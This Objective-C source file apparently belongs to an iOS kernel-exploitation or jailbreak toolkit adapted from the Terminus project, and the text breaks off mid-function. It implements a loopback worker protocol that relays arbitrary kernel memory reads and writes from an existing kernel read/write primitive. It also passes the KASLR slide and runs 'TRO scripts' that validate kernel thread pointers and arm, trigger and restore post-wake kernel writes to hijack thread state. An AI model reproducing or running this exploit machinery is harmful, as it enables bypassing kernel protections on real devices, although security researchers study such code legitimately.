// Adapted for Eagle from Revealer-team/Terminus PR #15
// (commit ae75bf8d2dc953b8dfd2ffc2cd852a90fe83aeb0, GPL-3.0).
// License and attribution: EagleSources/licenses/LICENSE_Terminus_GPL3.txt,
// EagleSources/licenses/NOTICE_Terminus.md.
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Wunused-variable"
#pragma clang diagnostic ignored "-Wunused-const-variable"
#import "EagleTerminusDuoWorkerIO.h"
#import "EagleTerminusDuoRemoteSession.h"
#import "EagleTerminusDuoOffsets.h"
#import "krw.h"

#import <arpa/inet.h>
#import <errno.h>
#import <limits.h>
#import <mach/arm/thread_status.h>
#import <mach/exception_types.h>
#import <netinet/in.h>
#import <stddef.h>
#import <string.h>
#import <sys/select.h>
#import <sys/socket.h>
#import <time.h>
#import <unistd.h>

#include <stdio.h>

static void RCIOWorkerTrace(NSString *format, ...) {
    static BOOL enabled = NO;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        const char *env = getenv("EAGLE_RC_VERBOSE");
        enabled = env && strcmp(env, "1") == 0;
    });
    if (!enabled) return;
    va_list ap;
    va_start(ap, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:ap];
    va_end(ap);
    fprintf(stderr, "[duo-worker] %s\n", line.UTF8String);
}

static NSString *const RCDuoWorkerIOErrorDomain =
    @"com.0xjohnny.krw.duo-worker-io";
static const uint16_t kDuoWorkerIOPort = 47193;
static const uint64_t kDuoWorkerIOMagic = UINT64_C(0x44554f57494f3031);
static const uint64_t kDuoWorkerTROResultMagic =
    UINT64_C(0x44554f54524f5231);
static const uint64_t kDuoWorkerTROCommandMagic =
    UINT64_C(0x44554f54524f4331);

enum {
    RCDuoWorkerCommandTrigger = 1,
    RCDuoWorkerCommandRestore = 2,
    RCDuoWorkerCommandStart = 3,
};

typedef NS_ENUM(uint32_t, RCDuoWorkerOp) {
    RCDuoWorkerOpRead = 1,
    RCDuoWorkerOpWrite64 = 2,
    RCDuoWorkerOpMax64 = 3,
    RCDuoWorkerOpQuiesce = 4,
    RCDuoWorkerOpClose = 5,
    RCDuoWorkerOpTROScript = 6,
    RCDuoWorkerOpWrite = 7,
    RCDuoWorkerOpReadSessionBegin = 8,
    RCDuoWorkerOpReadSessionEnd = 9,
};

enum { kDuoWorkerMaxWrite = 0x200 };

static const uint64_t kDuoWorkerTROStackSlot = UINT64_C(0x128);
static const uint64_t kDuoWorkerTROMaskSlot = UINT64_C(0x138);
static const uint64_t kDuoWorkerVAMask = UINT64_C(0x3ffffffffff);
static const uint64_t kDuoWorkerVASign = UINT64_C(0x20000000000);
static const uint64_t kDuoWorkerTagMask = UINT64_C(0x0f00000000000000);

_Static_assert(sizeof(RCDuoTROPostWakePlan) == 64,
               "TRO post-wake plan wire layout changed");
_Static_assert(sizeof(RCDuoTROPlan) == 128, "TRO plan wire layout changed");
_Static_assert(sizeof(RCDuoTROResult) == 48, "TRO result wire layout changed");

typedef struct {
    uint64_t magic;
    uint8_t token[16];
    uint64_t slide;
    uint64_t base;
} RCDuoWorkerHello;

typedef struct {
    uint64_t magic;
    uint64_t slide;
    uint64_t base;
    uint32_t status;
    uint32_t reserved;
} RCDuoWorkerHelloReply;

typedef struct {
    uint64_t magic;
    uint64_t address;
    uint64_t value;
    uint32_t sequence;
    uint32_t operation;
    uint32_t length;
    uint32_t reserved;
} RCDuoWorkerRequest;

typedef struct {
    uint64_t magic;
    uint32_t sequence;
    int32_t status;
    uint32_t length;
    uint32_t reserved;
    uint8_t data[64];
} RCDuoWorkerReply;

typedef struct {
    uint64_t magic;
    uint32_t sequence;
    int32_t status;
    RCDuoTROResult result;
} RCDuoWorkerTROResultFrame;

typedef struct {
    uint64_t magic;
    uint32_t sequence;
    uint32_t command;
} RCDuoWorkerTROCommandFrame;

_Static_assert(sizeof(RCDuoWorkerTROResultFrame) == 64,
               "TRO result frame wire layout changed");
_Static_assert(sizeof(RCDuoWorkerTROCommandFrame) == 16,
               "TRO command frame wire layout changed");

static NSError *RCIOError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:RCDuoWorkerIOErrorDomain code:code
                          userInfo:@{NSLocalizedDescriptionKey: message}];
}

static uint8_t gRCDuoLocalToken[16];
static BOOL gRCDuoLocalTokenEnabled;

void RCDuoWorkerIOPrepareLocalToken(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        arc4random_buf(gRCDuoLocalToken, sizeof(gRCDuoLocalToken));
    });
    gRCDuoLocalTokenEnabled = YES;
}

static BOOL RCIOParseToken(uint8_t token[16]) {
    NSArray<NSString *> *args = NSProcessInfo.processInfo.arguments;
    NSUInteger index = [args indexOfObject:@"--rc-token"];
    if (index == NSNotFound || index + 1 >= args.count) {
        if (!gRCDuoLocalTokenEnabled) return NO;
        memcpy(token, gRCDuoLocalToken, sizeof(gRCDuoLocalToken));
        return YES;
    }
    const char *hex = args[index + 1].UTF8String;
    if (!hex || strlen(hex) != 32) return NO;
    for (unsigned i = 0; i < 16; ++i) {
        unsigned value = 0;
        for (unsigned j = 0; j < 2; ++j) {
            char c = hex[2 * i + j];
            unsigned nibble = c >= '0' && c <= '9' ? (unsigned)(c - '0') :
                c >= 'a' && c <= 'f' ? (unsigned)(c - 'a' + 10) :
                c >= 'A' && c <= 'F' ? (unsigned)(c - 'A' + 10) : 16;
            if (nibble > 15) return NO;
            value = (value << 4) | nibble;
        }
        token[i] = (uint8_t)value;
    }
    return YES;
}

static BOOL RCIOTransfer(int fd, void *buffer, size_t size, BOOL writing) {
    uint8_t *bytes = buffer;
    size_t done = 0;
    while (done < size) {
        ssize_t count = writing ?
            send(fd, bytes + done, size - done, 0) :
            recv(fd, bytes + done, size - done, 0);
        if (count < 0 && errno == EINTR) continue;
        if (count <= 0) return NO;
        done += (size_t)count;
    }
    return YES;
}

static uint64_t RCIOMonotonicMilliseconds(void) {
    struct timespec now = {0};
    if (clock_gettime(CLOCK_MONOTONIC, &now) != 0) return 0;
    return (uint64_t)now.tv_sec * UINT64_C(1000) +
        (uint64_t)now.tv_nsec / UINT64_C(1000000);
}

static BOOL RCIOTransferTimedNonblocking(int fd, void *buffer, size_t size,
                                         BOOL writing, unsigned timeoutMs) {
    uint8_t *bytes = buffer;
    size_t done = 0;
    uint64_t started = RCIOMonotonicMilliseconds();
    while (done < size) {
        ssize_t count = writing ?
            send(fd, bytes + done, size - done, MSG_DONTWAIT) :
            recv(fd, bytes + done, size - done, MSG_DONTWAIT);
        if (count > 0) {
            done += (size_t)count;
            continue;
        }
        if (count == 0) return NO;
        if (errno == EINTR) continue;
        if (errno != EAGAIN && errno != EWOULDBLOCK) return NO;
        uint64_t now = RCIOMonotonicMilliseconds();
        if (!started || !now || now - started >= timeoutMs) return NO;
        usleep(10000);
    }
    return YES;
}

static void RCIOSetSocketOptions(int fd) {
    struct timeval timeout = {.tv_sec = 300};
    int noSigpipe = 1;
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &timeout, sizeof(timeout));
    setsockopt(fd, SOL_SOCKET, SO_NOSIGPIPE, &noSigpipe,
               sizeof(noSigpipe));
}

static struct sockaddr_in RCIOAddress(void) {
    struct sockaddr_in address = {0};
    address.sin_len = sizeof(address);
    address.sin_family = AF_INET;
    address.sin_port = htons(kDuoWorkerIOPort);
    address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    return address;
}

static BOOL RCIOExchange(RCDuoWorkerIO *io, RCDuoWorkerOp operation,
                          uint64_t address, uint64_t value,
                          void *output, size_t length,
                          int32_t *remoteStatus, NSError **error) {
    if (!io || io->fd < 0 || io->sequence == UINT32_MAX ||
        io->pendingScriptSequence != 0) {
        if (error) *error = RCIOError(1, @"worker I/O is disconnected");
        return NO;
    }
    if (operation == RCDuoWorkerOpRead && (!output || !length ||
        length > sizeof(((RCDuoWorkerReply *)0)->data))) {
        if (error) *error = RCIOError(2, @"invalid worker read length");
        return NO;
    }
    RCDuoWorkerRequest request = {
        .magic = kDuoWorkerIOMagic,
        .address = address,
        .value = value,
        .sequence = ++io->sequence,
        .operation = operation,
        .length = (uint32_t)length,
    };
    RCDuoWorkerReply reply = {0};
    BOOL exchanged =
        RCIOTransfer(io->fd, &request, sizeof(request), YES) &&
        RCIOTransfer(io->fd, &reply, sizeof(reply), NO);
    uint32_t expectedReplyLength =
        operation == RCDuoWorkerOpRead && reply.status == KRWStatusOK ?
            (uint32_t)length : 0;
    BOOL valid = exchanged && reply.magic == kDuoWorkerIOMagic &&
        reply.sequence == request.sequence &&
        reply.length == expectedReplyLength;
    if (remoteStatus)
        *remoteStatus = valid ? reply.status : KRWStatusInvalidArgument;
    if (!valid || reply.status != KRWStatusOK) {
        if (error) *error = RCIOError(
            valid ? reply.status : 3,
            [NSString stringWithFormat:
                @"worker op=%u seq=%u address=0x%016llx exchange=%d status=%d errno=%d",
                operation, request.sequence, address, exchanged,
                reply.status, errno]);
        return NO;
    }
    if (operation == RCDuoWorkerOpRead)
        memcpy(output, reply.data, length);
    return YES;
}

static BOOL RCIOExchangeRetried(RCDuoWorkerIO *io,
                                RCDuoWorkerOp operation,
                                uint64_t address, uint64_t value,
                                void *output, size_t length,
                                NSError **error) {
    NSError *attemptError = nil;
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        int32_t remoteStatus = KRWStatusInvalidArgument;
        attemptError = nil;
        if (RCIOExchange(io, operation, address, value,
                         output, length, &remoteStatus,
                         &attemptError)) return YES;
        if (remoteStatus != KRWStatusPrimitiveFailed || attempt == 3)
            break;
        fprintf(stderr,
            "RC DUO WORKER_IO transient_retry op=%u address=0x%016llx attempt=%u remote_status=%d error_code=%ld error=%s\n",
            operation, address, attempt, remoteStatus,
            (long)attemptError.code,
            attemptError.localizedDescription.UTF8String ?: "unknown");
        NSError *drainError = nil;
        if (!RCIOExchange(io, RCDuoWorkerOpQuiesce, 0, 0,
                          NULL, 0, NULL, &drainError)) {
            attemptError = drainError;
            break;
        }
        usleep(100000);
    }
    if (error) *error = attemptError;
    return NO;
}

BOOL RCDuoWorkerIOConnect(RCDuoWorkerIO *io,
                          const _Atomic BOOL *expired,
                          NSError **error) {
    if (!io || !krw_duo_remotecall_milestone_is_supported() ||
        !krw_is_ready()) {
        if (error) *error = RCIOError(4, @"exact Duo KRW is not ready");
        return NO;
    }
    uint8_t token[16] = {0};
    if (!RCIOParseToken(token)) {
        if (error) *error = RCIOError(5, @"missing 128-bit worker token");
        return NO;
    }
    KRWInfo info = krw_info();
    *io = (RCDuoWorkerIO){
        .fd = -1,
        .slide = info.kernelSlide,
        .base = info.kernelBase,
    };
    fprintf(stderr,
        "RC DUO WORKER_IO handoff_mode=socket-frame nonblocking=1\n");
    struct sockaddr_in address = RCIOAddress();
    // A cold exact-build KASLR scan can outlast two minutes. The controller
    // remains under its continued-processing task while this waits, and the
    // expiry flag still stops the loop promptly.
    for (unsigned attempt = 1; attempt <= 300 &&
         (!expired || !atomic_load(expired)); ++attempt) {
        int fd = socket(AF_INET, SOCK_STREAM, 0);
        if (fd < 0) break;
        RCIOSetSocketOptions(fd);
        if (connect(fd, (struct sockaddr *)&address, sizeof(address)) == 0) {
            RCDuoWorkerHello hello = {
                .magic = kDuoWorkerIOMagic,
                .slide = info.kernelSlide,
                .base = info.kernelBase,
            };
            memcpy(hello.token, token, sizeof(token));
            RCDuoWorkerHelloReply reply = {0};
            BOOL exchanged =
                RCIOTransfer(fd, &hello, sizeof(hello), YES) &&
                RCIOTransfer(fd, &reply, sizeof(reply), NO);
            if (exchanged && reply.magic == kDuoWorkerIOMagic &&
                reply.status == 0 && reply.slide == info.kernelSlide &&
                reply.base == info.kernelBase) {
                io->fd = fd;
                fprintf(stderr,
                    "RC DUO WORKER_IO connected=1 attempt=%u slide=0x%016llx\n",
                    attempt, info.kernelSlide);
                return YES;
            }
            close(fd);
            if (error) *error = RCIOError(6,
                @"worker handshake failed or boot slide mismatched");
            return NO;
        }
        close(fd);
        sleep(1);
    }
    if (error) *error = RCIOError(7, @"foreground worker did not connect");
    return NO;
}

BOOL RCDuoWorkerIORead(RCDuoWorkerIO *io, uint64_t address,
                       void *output, size_t size, NSError **error) {
    uint8_t *bytes = output;
    size_t done = 0;
    while (done < size) {
        size_t remaining = size - done;
        size_t chunk = MIN(remaining,
            sizeof(((RCDuoWorkerReply *)0)->data));
        if (!RCIOExchangeRetried(
                io, RCDuoWorkerOpRead, address + done, 0,
                bytes + done, chunk, error)) return NO;
        done += chunk;
    }
    return size != 0;
}

BOOL RCDuoWorkerIOReadSessionBegin(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || io->readSessionActive ||
        io->pendingScriptSequence) {
        if (error) *error = RCIOError(19,
            @"invalid worker read-session begin");
        return NO;
    }
    BOOL began = RCIOExchangeRetried(
        io, RCDuoWorkerOpReadSessionBegin, 0, 0, NULL, 0, error);
    if (began) io->readSessionActive = 1;
    return began;
}

BOOL RCDuoWorkerIOReadSessionEnd(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || !io->readSessionActive ||
        io->pendingScriptSequence) {
        if (error) *error = RCIOError(20,
            @"invalid worker read-session end");
        return NO;
    }
    BOOL ended = RCIOExchange(
        io, RCDuoWorkerOpReadSessionEnd, 0, 0, NULL, 0, NULL, error);
    if (ended) io->readSessionActive = 0;
    return ended;
}

BOOL RCDuoWorkerIOWrite(RCDuoWorkerIO *io, uint64_t address,
                        const void *input, size_t size, NSError **error) {
    if (!io || io->fd < 0 || io->sequence == UINT32_MAX ||
        io->pendingScriptSequence ||
        !input || !size ||
        size > kDuoWorkerMaxWrite) {
        if (error) *error = RCIOError(15, @"invalid worker buffer write");
        return NO;
    }
    RCDuoWorkerRequest request = {
        .magic = kDuoWorkerIOMagic,
        .address = address,
        .sequence = ++io->sequence,
        .operation = RCDuoWorkerOpWrite,
        .length = (uint32_t)size,
    };
    RCDuoWorkerReply reply = {0};
    BOOL exchanged =
        RCIOTransfer(io->fd, &request, sizeof(request), YES) &&
        RCIOTransfer(io->fd, (void *)input, size, YES) &&
        RCIOTransfer(io->fd, &reply, sizeof(reply), NO);
    BOOL valid = exchanged && reply.magic == kDuoWorkerIOMagic &&
        reply.sequence == request.sequence && reply.length == 0;
    if (!valid || reply.status != KRWStatusOK) {
        if (error) *error = RCIOError(
            valid ? reply.status : 16,
            [NSString stringWithFormat:
                @"worker buffer write seq=%u address=0x%016llx length=%zu exchange=%d status=%d errno=%d",
                request.sequence, address, size, exchanged,
                reply.status, errno]);
        return NO;
    }
    return YES;
}

BOOL RCDuoWorkerIOWrite64(RCDuoWorkerIO *io, uint64_t address,
                          uint64_t value, NSError **error) {
    if (address & 7) {
        if (error) *error = RCIOError(8, @"unaligned worker exact write");
        return NO;
    }
    return RCIOExchangeRetried(
        io, RCDuoWorkerOpWrite64, address, value, NULL, 0, error);
}

BOOL RCDuoWorkerIOMax64(RCDuoWorkerIO *io, uint64_t address,
                        uint64_t value, NSError **error) {
    if (address & 7) {
        if (error) *error = RCIOError(9, @"unaligned worker max write");
        return NO;
    }
    return RCIOExchangeRetried(
        io, RCDuoWorkerOpMax64, address, value, NULL, 0, error);
}

BOOL RCDuoWorkerIOQuiesce(RCDuoWorkerIO *io, NSError **error) {
    if (io && io->fd < 0 && io->terminalScriptQuiesced) {
        fprintf(stderr,
            "RC DUO WORKER_IO quiesce=PASS source=terminal-script-state\n");
        return YES;
    }
    return RCIOExchange(io, RCDuoWorkerOpQuiesce, 0, 0,
                        NULL, 0, NULL, error);
}

BOOL RCDuoWorkerIOTROBegin(RCDuoWorkerIO *io,
                            const RCDuoTROPlan *plan, NSError **error) {
    if (!io || io->fd < 0 || io->sequence == UINT32_MAX ||
        io->pendingScriptSequence || !plan || plan->reserved) {
        if (error) *error = RCIOError(10, @"invalid TRO script session");
        return NO;
    }
    RCDuoWorkerRequest request = {
        .magic = kDuoWorkerIOMagic,
        .sequence = ++io->sequence,
        .operation = RCDuoWorkerOpTROScript,
        .length = sizeof(*plan),
    };
    fprintf(stderr, "RC DUO WORKER_IO script_send seq=%u state=begin\n",
            request.sequence);
    BOOL sent = RCIOTransfer(io->fd, &request, sizeof(request), YES) &&
        RCIOTransfer(io->fd, (void *)plan, sizeof(*plan), YES);
    fprintf(stderr, "RC DUO WORKER_IO script_send seq=%u sent=%d\n",
            request.sequence, sent);
    if (!sent) {
        if (error) *error = RCIOError(11, @"TRO script request send failed");
        return NO;
    }
    // The worker performs the owner store before this acknowledgement. A
    // missing acknowledgement therefore leaves the owned threads quarantined.
    io->pendingScriptSequence = request.sequence;
    RCDuoWorkerReply reply = {0};
    BOOL received = RCIOTransferTimedNonblocking(
        io->fd, &reply, sizeof(reply), NO, 180000);
    fprintf(stderr,
        "RC DUO WORKER_IO script_owner_ack seq=%u received=%d status=%d mode=socket-frame errno=%d\n",
        request.sequence, received, reply.status, received ? 0 : errno);
    if (!received || reply.magic != kDuoWorkerIOMagic ||
        reply.sequence != request.sequence || reply.length != 0 ||
        reply.status != KRWStatusOK) {
        if (error) *error = RCIOError(12,
            @"TRO script owner store was not acknowledged");
        return NO;
    }
    return YES;
}

BOOL RCDuoWorkerIOTROFinish(RCDuoWorkerIO *io,
                             RCDuoTROResult *result, NSError **error) {
    if (!io || io->fd < 0 || !io->pendingScriptSequence || !result) {
        if (error) *error = RCIOError(13, @"TRO script is not pending");
        return NO;
    }
    uint32_t sequence = io->pendingScriptSequence;
    fprintf(stderr,
            "RC DUO WORKER_IO script_result_wait seq=%u mode=socket-frame nonblocking=1\n",
            sequence);
    RCDuoWorkerTROCommandFrame startFrame = {
        .magic = kDuoWorkerTROCommandMagic,
        .sequence = sequence,
        .command = RCDuoWorkerCommandStart,
    };
    BOOL startSent = RCIOTransferTimedNonblocking(
        io->fd, &startFrame, sizeof(startFrame), YES, 5000);
    fprintf(stderr,
        "RC DUO WORKER_IO script_start seq=%u sent=%d errno=%d\n",
        sequence, startSent, startSent ? 0 : errno);
    if (!startSent) {
        if (error) *error = RCIOError(13,
            @"TRO script start frame failed");
        return NO;
    }
    uint64_t started = RCIOMonotonicMilliseconds();
    RCDuoWorkerTROResultFrame frame = {0};
    BOOL received = RCIOTransferTimedNonblocking(
        io->fd, &frame, sizeof(frame), NO, 180000);
    BOOL valid = received && frame.magic == kDuoWorkerTROResultMagic &&
        frame.sequence == sequence;
    int status = valid ? frame.status : KRWStatusPrimitiveFailed;
    if (valid) {
        *result = frame.result;
        BOOL postWake =
            (result->flags & RCDuoTROResultPostWakeArmed) != 0;
        io->terminalScriptQuiesced = !postWake &&
            (result->flags & RCDuoTROResultQuiesced) != 0;
        io->postWakeScriptSequence = postWake ? sequence : 0;
        io->postWakeTriggered = 0;
        io->pendingScriptSequence = 0;
        if (!postWake) {
            close(io->fd);
            io->fd = -1;
        }
    }
    uint64_t now = RCIOMonotonicMilliseconds();
    unsigned waitMs = started && now && now >= started ?
        (unsigned)MIN(now - started, UINT_MAX) : 0;
    fprintf(stderr,
        "RC DUO WORKER_IO script_result seq=%u mode=socket-frame valid=%d received=%d status=%d phase=%u flags=0x%x wait_ms=%u errno=%d\n",
        sequence, valid, received, status, valid ? result->phase : 0,
        valid ? result->flags : 0, waitMs, valid ? 0 : errno);
    if (!valid || status != KRWStatusOK) {
        if (error) *error = RCIOError(14, [NSString stringWithFormat:
            @"TRO script failed at phase %u status %d",
            valid ? result->phase : 0, status]);
        return NO;
    }
    return YES;
}

static BOOL RCIOSendPostWakeCommand(RCDuoWorkerIO *io, uint32_t command,
                                    NSError **error, NSString *label) {
    uint32_t sequence = io ? io->postWakeScriptSequence : 0;
    if (!io || io->fd < 0 || !sequence) {
        if (error) *error = RCIOError(18,
            [NSString stringWithFormat:@"%@ script is not pending", label]);
        return NO;
    }
    RCDuoWorkerTROCommandFrame frame = {
        .magic = kDuoWorkerTROCommandMagic,
        .sequence = sequence,
        .command = command,
    };
    BOOL sent = RCIOTransferTimedNonblocking(
        io->fd, &frame, sizeof(frame), YES, 5000);
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_command label=%s seq=%u command=%u sent=%d mode=socket-frame errno=%d\n",
        label.UTF8String ?: "unknown", sequence, command, sent,
        sent ? 0 : errno);
    if (!sent) {
        if (error) *error = RCIOError(20, [NSString stringWithFormat:
            @"%@ command frame failed", label]);
        return NO;
    }
    return YES;
}

static BOOL RCIOWaitPostWakeCompletion(RCDuoWorkerIO *io,
                                       uint32_t expectedPhase,
                                       uint32_t requiredFlags,
                                       NSError **error,
                                       NSString *label) {
    uint32_t sequence = io ? io->postWakeScriptSequence : 0;
    if (!io || io->fd < 0 || !sequence) {
        if (error) *error = RCIOError(18,
            [NSString stringWithFormat:@"%@ script is not pending", label]);
        return NO;
    }
    uint64_t started = RCIOMonotonicMilliseconds();
    RCDuoWorkerTROResultFrame frame = {0};
    BOOL received = RCIOTransferTimedNonblocking(
        io->fd, &frame, sizeof(frame), NO, 180000);
    BOOL valid = received && frame.magic == kDuoWorkerTROResultMagic &&
        frame.sequence == sequence && frame.result.phase == expectedPhase;
    int status = valid ? frame.status : KRWStatusPrimitiveFailed;
    uint32_t flags = valid ? frame.result.flags : 0;
    uint64_t now = RCIOMonotonicMilliseconds();
    unsigned waitMs = started && now && now >= started ?
        (unsigned)MIN(now - started, UINT_MAX) : 0;
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_result label=%s seq=%u valid=%d received=%d status=%d phase=%u flags=0x%x wait_ms=%u errno=%d\n",
        label.UTF8String ?: "unknown", sequence, valid, received, status,
        valid ? frame.result.phase : 0, flags, waitMs,
        valid ? 0 : errno);
    if (!valid || status != KRWStatusOK ||
        (flags & requiredFlags) != requiredFlags) {
        if (error) *error = RCIOError(19, [NSString stringWithFormat:
            @"%@ failed at phase %u status %d flags 0x%x",
            label, valid ? frame.result.phase : 0, status, flags]);
        return NO;
    }
    return YES;
}

BOOL RCDuoWorkerIOTROTrigger(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || !io->postWakeScriptSequence ||
        io->postWakeTriggered) {
        if (error) *error = RCIOError(18,
            @"post-wake trigger script is not armed");
        return NO;
    }
    if (!RCIOSendPostWakeCommand(
            io, RCDuoWorkerCommandTrigger, error, @"trigger")) return NO;
    BOOL passed = RCIOWaitPostWakeCompletion(
        io, 8, RCDuoTROResultTriggered | RCDuoTROResultQuiesced,
        error, @"trigger");
    if (passed) io->postWakeTriggered = 1;
    return passed;
}

BOOL RCDuoWorkerIOTRORestore(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || !io->postWakeScriptSequence) {
        if (error) *error = RCIOError(18,
            @"post-wake restore script is not armed");
        return NO;
    }
    if (!RCIOSendPostWakeCommand(
            io, RCDuoWorkerCommandRestore, error, @"restore")) return NO;
    BOOL passed = RCIOWaitPostWakeCompletion(
        io, 9, RCDuoTROResultRestored | RCDuoTROResultQuiesced,
        error, @"restore");
    if (passed) {
        io->terminalScriptQuiesced = 1;
        io->postWakeScriptSequence = 0;
        io->postWakeTriggered = 0;
    }
    return passed;
}

void RCDuoWorkerIOClose(RCDuoWorkerIO *io) {
    if (!io) return;
    if (io->fd >= 0) {
        if (io->readSessionActive && !io->pendingScriptSequence &&
            !io->postWakeScriptSequence) {
            RCDuoWorkerIOReadSessionEnd(io, NULL);
        }
        if (!io->pendingScriptSequence && !io->postWakeScriptSequence)
            RCIOExchange(io, RCDuoWorkerOpClose, 0, 0,
                         NULL, 0, NULL, NULL);
        close(io->fd);
        io->fd = -1;
    }
}

static BOOL RCIOIsKernelPointer(uint64_t value) {
    return RCDuoWorkerIsKernelPointer(value);
}

static uint64_t RCIOPointerForAccess(uint64_t raw) {
    return RCDuoWorkerCanonicalizePointer(raw);
}

static BOOL RCIOWorkerRead64(uint64_t address, uint64_t *value,
                             const char *phase) {
    RCIOWorkerTrace(@"read_begin phase=%s addr=0x%016llx", phase, address);
    fprintf(stderr,
        "RC DUO WORKER_IO script_read phase=%s address=0x%016llx state=begin\n",
        phase, address);
    int status = krw_kreadbuf(address, value, sizeof(*value));
    RCIOWorkerTrace(@"read_done phase=%s addr=0x%016llx status=%d value=0x%016llx",
        phase, address, status, status == KRWStatusOK ? *value : 0);
    fprintf(stderr,
        "RC DUO WORKER_IO script_read phase=%s address=0x%016llx state=done status=%d value=0x%016llx\n",
        phase, address, status, status == KRWStatusOK ? *value : 0);
    return status == KRWStatusOK;
}

static BOOL RCIOWorkerSendResultFrame(int client, uint32_t sequence,
                                      int status,
                                      const RCDuoTROResult *result,
                                      BOOL terminal) {
    RCDuoWorkerTROResultFrame frame = {
        .magic = kDuoWorkerTROResultMagic,
        .sequence = sequence,
        .status = status,
        .result = *result,
    };
    BOOL sent = RCIOTransferTimedNonblocking(
        client, &frame, sizeof(frame), YES, 5000);
    fprintf(stderr,
        "RC DUO WORKER_IO script_result_frame seq=%u status=%d phase=%u flags=0x%x sent=%d terminal=%d errno=%d\n",
        sequence, status, result->phase, result->flags, sent, terminal,
        sent ? 0 : errno);
    return sent;
}

static BOOL RCIOWorkerWaitCommandFrame(int client, uint32_t sequence,
                                       uint32_t command,
                                       uint32_t timeoutMs) {
    uint64_t started = RCIOMonotonicMilliseconds();
    RCDuoWorkerTROCommandFrame frame = {0};
    BOOL received = RCIOTransferTimedNonblocking(
        client, &frame, sizeof(frame), NO, timeoutMs);
    BOOL valid = received && frame.magic == kDuoWorkerTROCommandMagic &&
        frame.sequence == sequence && frame.command == command;
    uint64_t now = RCIOMonotonicMilliseconds();
    unsigned waitMs = started && now && now >= started ?
        (unsigned)MIN(now - started, UINT_MAX) : 0;
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_command_frame command=%u seq=%u received=%d valid=%d wait_ms=%u timeout_ms=%u errno=%d\n",
        command, sequence, received, valid, waitMs, timeoutMs,
        valid ? 0 : errno);
    return valid;
}

static int RCIOWorkerRestorePostWake(
    const RCDuoTROPostWakePlan *postWake,
    const KRWDuoRemoteCallOffsets *o) {
    (void)o;
    int finalStatus = KRWStatusOK;
    for (unsigned i = 0; i < 2; ++i) {
        int status = krw_kwrite64_exact(postWake->restoreAddress[i],
                                         postWake->restoreValue[i]);
        fprintf(stderr,
            "RC DUO WORKER_IO post_wake_restore index=%u address=0x%016llx value=0x%016llx status=%d\n",
            i, postWake->restoreAddress[i], postWake->restoreValue[i],
            status);
        if (status != KRWStatusOK && finalStatus == KRWStatusOK)
            finalStatus = status;
    }
    int quiesceStatus = krw_transport_quiesce(180000);
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_restore_quiesce status=%d\n",
        quiesceStatus);
    if (quiesceStatus != KRWStatusOK && finalStatus == KRWStatusOK)
        finalStatus = quiesceStatus;
    return finalStatus;
}

static BOOL RCIOWorkerTROScript(
    int client, const RCDuoWorkerRequest *request) {
    RCDuoWorkerReply ack = {
        .magic = kDuoWorkerIOMagic,
        .sequence = request->sequence,
        .status = KRWStatusInvalidArgument,
    };
    if (request->length != sizeof(RCDuoTROPlan) ||
        request->address || request->value) {
        RCIOTransfer(client, &ack, sizeof(ack), YES);
        return NO;
    }
    RCDuoTROPlan plan = {0};
    if (!RCIOTransfer(client, &plan, sizeof(plan), NO)) return NO;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    BOOL hasPostWake = plan.postWake.triggerAddress != 0;
    BOOL postWakeValid = YES;
    if (hasPostWake) {
        postWakeValid = (plan.postWake.triggerAddress & 7) == 0 &&
            RCIOIsKernelPointer(plan.postWake.triggerAddress) &&
            plan.postWake.reserved[0] == 0 &&
            plan.postWake.reserved[1] == 0 &&
            (plan.behavior ==
                 (EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES) ||
             plan.behavior ==
                 (EXCEPTION_STATE | MACH_EXCEPTION_CODES));
        for (unsigned i = 0; i < 2 && postWakeValid; ++i) {
            postWakeValid = plan.postWake.restoreAddress[i] != 0 &&
                (plan.postWake.restoreAddress[i] & 7) == 0 &&
                RCIOIsKernelPointer(plan.postWake.restoreAddress[i]);
        }
    } else {
        postWakeValid = plan.postWake.triggerValue == 0 &&
            plan.postWake.reserved[0] == 0 &&
            plan.postWake.reserved[1] == 0;
        for (unsigned i = 0; i < 2 && postWakeValid; ++i) {
            postWakeValid = plan.postWake.restoreAddress[i] == 0 &&
                plan.postWake.restoreValue[i] == 0;
        }
    }
    BOOL behaviorValid =
        (plan.behavior == (EXCEPTION_STATE | MACH_EXCEPTION_CODES) ||
         plan.behavior == (EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES)) &&
        plan.flavor == ARM_THREAD_STATE64;
    BOOL valid = !plan.reserved && plan.ownerCtid > 0 &&
        plan.ownerCtid < UINT32_C(0x40000000) &&
        RCIOIsKernelPointer(plan.helperThread) &&
        RCIOIsKernelPointer(plan.dummyThread) &&
        RCIOIsKernelPointer(plan.dummyTro) &&
        RCIOIsKernelPointer(plan.targetTro) &&
        plan.dummyTro != plan.targetTro &&
        plan.dummyMutex == plan.dummyThread +
            o->thread_mutex_lck_mtx_data &&
        (plan.dummyMutex & 7) == 0 && plan.masks != 0 &&
        behaviorValid && postWakeValid;
    if (!valid) {
        fprintf(stderr, "RC DUO WORKER_IO script_plan=INVALID\n");
        RCIOTransfer(client, &ack, sizeof(ack), YES);
        return NO;
    }
    fprintf(stderr,
        "RC DUO WORKER_IO script_plan=PASS seq=%u helper=0x%016llx dummy=0x%016llx target_tro=0x%016llx mutex=0x%016llx behavior=0x%x flavor=%u post_wake=%d\n",
        request->sequence, plan.helperThread, plan.dummyThread,
        plan.targetTro, plan.dummyMutex, plan.behavior, plan.flavor,
        hasPostWake);
